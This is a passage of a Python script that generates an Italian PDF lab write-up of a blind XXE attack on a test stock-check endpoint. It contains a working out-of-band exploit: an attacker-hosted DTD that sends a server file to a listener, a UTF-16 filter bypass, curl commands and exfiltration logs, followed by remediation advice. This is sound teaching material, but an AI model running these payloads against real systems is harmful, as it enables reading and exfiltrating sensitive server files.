    "&nbsp;&nbsp;&nbsp;&nbsp;-H &#39;Content-Type: application/xml&#39; --data-binary @/root/payload16.xml; echo",
    "&lt;stockResponse&gt;&lt;availability&gt;non disponibile&lt;/availability&gt;&lt;/stockResponse&gt;",
]))
story.append(P("Il dettaglio che molti si perdono: la risposta &egrave; passata da &ldquo;disponibile&rdquo; (con "
               "1001) a &ldquo;non disponibile&rdquo;. L&#39;entit&agrave; &egrave; stata risolta davvero e dentro "
               "productId &egrave; finito il contenuto del file, che non &egrave; un codice prodotto. Quindi il "
               "file viene letto, ma il valore non torna mai indietro: la vulnerabilit&agrave; &egrave; CIECA. "
               "Questa differenza &egrave; un oracolo da un bit, e serve a confermare la falla prima ancora di "
               "esfiltrare.", "Bodyc"))

story.append(P("9. Il canale fuori banda e l&#39;esfiltrazione &mdash; Flag 2 e Flag 3", "H3c"))
story.append(P("Perch&eacute; serve un DTD esterno: dentro il documento (subset interno) non si pu&ograve; usare "
               "un&#39;entit&agrave; parametrica dentro il valore di un&#39;altra dichiarazione di entit&agrave;. In "
               "un DTD esterno si pu&ograve;. Quindi si fa scaricare al server un DTD ospitato dall&#39;attaccante. "
               "Sulla Kali, primo terminale, il DTD e il listener:", "Bodyc"))
story.append(code_block([
    "mkdir -p /root/oob &amp;&amp; cd /root/oob",
    "cat &gt; malicious.dtd &lt;&lt;&#39;FINE&#39;",
    "&lt;!ENTITY % file SYSTEM &quot;file:///etc/meridian/node-id&quot;&gt;",
    "&lt;!ENTITY % eval &quot;&lt;!ENTITY &amp;#x25; exfil SYSTEM &#39;http://198.51.100.50:8000/?x=%file;&#39;&gt;&quot;&gt;",
    "%eval;",
    "%exfil;",
    "FINE",
    "python3 -m http.server 8000",
]))
story.append(P("Tre entit&agrave; da spiegare una per una, il punto in cui si bloccano pi&ugrave; studenti: "
               "<font face=\"Courier\">%file</font> legge il file e vale il suo contenuto; "
               "<font face=\"Courier\">%eval</font>, quando viene richiamata, dichiara al volo una terza "
               "entit&agrave;, <font face=\"Courier\">exfil</font>, che ha gi&agrave; dentro l&#39;indirizzo il "
               "valore di <font face=\"Courier\">%file</font>; <font face=\"Courier\">%exfil</font> viene "
               "richiamata e fa la richiesta HTTP verso l&#39;attaccante. Il <font face=\"Courier\">&amp;#x25;</font> "
               "&egrave; un <font face=\"Courier\">%</font> scritto in modo che venga interpretato al secondo giro "
               "e non subito: se si scrive <font face=\"Courier\">%</font> semplice il parser prova a espanderlo "
               "mentre sta ancora leggendo la dichiarazione.", "Bodyc"))
story.append(P("Sulla Kali, secondo terminale, il documento da mandare, sempre in UTF-16:", "Bodyc"))
story.append(code_block([
    "cat &gt; /root/attacco.xml &lt;&lt;&#39;FINE&#39;",
    "&lt;?xml version=&quot;1.0&quot; encoding=&quot;UTF-8&quot;?&gt;",
    "&lt;!DOCTYPE stockCheck [&lt;!ENTITY % xxe SYSTEM &quot;http://198.51.100.50:8000/malicious.dtd&quot;&gt; %xxe;]&gt;",
    "&lt;stockCheck&gt;&lt;productId&gt;1001&lt;/productId&gt;&lt;/stockCheck&gt;",
    "FINE",
    "python3 -c &quot;open(&#39;/root/attacco16.xml&#39;,&#39;wb&#39;).write(open(&#39;/root/attacco.xml&#39;)"
    ".read().encode(&#39;utf-16&#39;))&quot;",
    "curl -s -X POST http://203.0.113.10/cgi-bin/partner-stock-check.py \\",
    "&nbsp;&nbsp;&nbsp;&nbsp;-H &#39;Content-Type: application/xml&#39; --data-binary @/root/attacco16.xml; echo",
    "",
    "&lt;stockResponse&gt;&lt;availability&gt;disponibile&lt;/availability&gt;&lt;/stockResponse&gt;",
]))
story.append(P("La risposta &egrave; identica a quella di una richiesta legittima: dal lato applicativo non si "
               "vede niente. Il dato &egrave; passato dall&#39;altra parte. Nel terminale del listener:", "Bodyc"))
story.append(code_block([
    "203.0.113.10 - - [04/Dec/2026 15:55:44] \"GET /malicious.dtd HTTP/1.0\" 200 -",
    "203.0.113.10 - - [04/Dec/2026 15:55:44] \"GET /?x=meridian-web01 HTTP/1.0\" 200 -",
]))
story.append(P("Due tempi: il server scarica il DTD dell&#39;attaccante, poi il server stesso riporta il contenuto "
               "del file incollato nell&#39;indirizzo. Le richieste arrivano come HTTP/1.0, non HTTP/1.1: libxml2 "
               "usa un client HTTP minimale, diverso da un browser o da curl. Le richieste arrivano da "
               "203.0.113.10, cio&egrave; dal server, non dal browser di chi attacca: &egrave; la prova che il "
               "traffico parte dal bersaglio &rarr; FLAG{203.0.113.10}. Il valore dopo <font face=\"Courier\">x="
               "</font> &egrave; il contenuto del file esfiltrato &rarr; FLAG{meridian-web01}.", "Bodyc"))
story.append(P("La catena in una riga: robots.txt &rarr; /partner/ non linkata &rarr; commento dimenticato nella "
               "home page &rarr; .bak in /legacy-build/ con il percorso del file &rarr; formato ricavato "
               "intercettando il modulo &rarr; XXE classico respinto &rarr; il filtro guarda i byte, il parser "
               "guarda il BOM &rarr; UTF-16 &rarr; l&#39;oracolo da un bit conferma la lettura, ma la "
               "vulnerabilit&agrave; resta cieca &rarr; DTD esterno con entit&agrave; parametriche &rarr; dato "
               "esfiltrato.", "Bodyc"))

story.append(P("10. Riepilogo del finding", "H3c"))
story.append(P("Un endpoint che elabora XML senza disabilitare le entit&agrave; esterne pu&ograve; essere indotto a "
               "leggere qualunque file leggibile dal processo che lo esegue e a spedirlo, di sua iniziativa, a un "
               "indirizzo scelto dall&#39;attaccante &mdash; anche quando la risposta originale non mostra mai nulla "
               "di utile. Qui l&#39;impatto &egrave; stato dimostrato con un file innocuo (/etc/meridian/node-id), "
               "ma lo stesso meccanismo raggiungerebbe allo stesso modo file ben pi&ugrave; sensibili (chiavi, file "
               "di configurazione con credenziali) ovunque il processo abbia permesso di lettura. Rimedi: "
               "disattivare il caricamento di DTD ed entit&agrave; esterne nel parser (in lxml: "
               "<font face=\"Courier\">XMLParser(load_dtd=False, resolve_entities=False, no_network=True)</font>), "
               "non filtrare per parole chiave sui byte grezzi del corpo &mdash; il filtro byte-level qui presente "
               "non &egrave; un rimedio valido, essendo aggirabile con qualunque ricodifica che il parser accetti "
               "ma il filtro non riconosca (qui UTF-16, altrove potrebbe essere un&#39;altra codifica o un altro "
               "trucco di normalizzazione) &mdash; e bloccare in uscita dal server web il traffico verso "
               "Internet, cos&igrave; che anche un parser mal configurato non possa comunque contattare un "
               "listener esterno. In questo ambiente quel controllo &egrave; deliberatamente assente: il "
               "firewall di VyOS consente l&#39;uscita dal segmento Meridian verso quello dell&#39;analista "
               "(sezione 2) &mdash; ed &egrave; esattamente la condizione che quest&#39;ultimo rimedio "
               "eliminerebbe. Non &egrave; un rimedio teorico: &egrave; la leva di rete che ha reso possibile "
               "completare questo stesso lab.", "Bodyc"))

doc = SimpleDocTemplate(OUT_PDF, pagesize=A4,
                         leftMargin=20 * mm, rightMargin=20 * mm,
                         topMargin=16 * mm, bottomMargin=16 * mm)
doc.build(story)
print("wrote", OUT_PDF)
